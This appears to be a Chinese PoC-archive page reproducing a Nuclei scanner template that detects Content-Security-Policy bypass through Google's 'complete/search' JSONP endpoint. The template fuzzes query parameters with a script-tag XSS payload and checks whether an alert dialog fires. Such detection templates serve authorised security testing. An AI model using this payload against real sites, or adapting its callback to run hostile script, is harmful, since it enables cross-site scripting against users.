---
title: 'google-complete-csp-bypass: Content-Security-Policy Bypass - Google Complete'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Google Complete
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-complete-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/S5CMv3kd8ob1G3woV_MLqNv2tg5xisukBHcf-b1q2DFg4qkfFw_vUDhiBJwIqbofNedUjxhb_a-BJAkz99rreUhCudiT9dRhbuuC4ynBd0DhV7ZYIc5K
references:
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://csp-evaluator.withgoogle.com/
- https://github.com/renniepak/CSPBypass
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
---

# google-complete-csp-bypass: Content-Security-Policy Bypass - Google Complete

> 数据来源：[BiuPoC](https://poc.biu.life/ti/S5CMv3kd8ob1G3woV_MLqNv2tg5xisukBHcf-b1q2DFg4qkfFw_vUDhiBJwIqbofNedUjxhb_a-BJAkz99rreUhCudiT9dRhbuuC4ynBd0DhV7ZYIc5K) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Google Complete
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-complete-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google Complete
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-complete,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "google.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_complete_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www.google.com/complete/search?client=chrome&jsonp=alert(1)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_complete_csp_xss == true"
# digest: 4b0a00483046022100b919aab6cba1feda8ce6944c4d6a10337db0a18a79611f21a422495ba3fefe360221008593d2750fd147e3b6d9d27f85f454c37014e793d43b6d6def7853a56c68618a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-complete-csp-bypass-content-security-policy-bypass-google-complete.yaml`](../../pocs/2025/2025_google-complete-csp-bypass-content-security-policy-bypass-google-complete.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-complete-csp-bypass.yaml
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://csp-evaluator.withgoogle.com/
- https://github.com/renniepak/CSPBypass
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
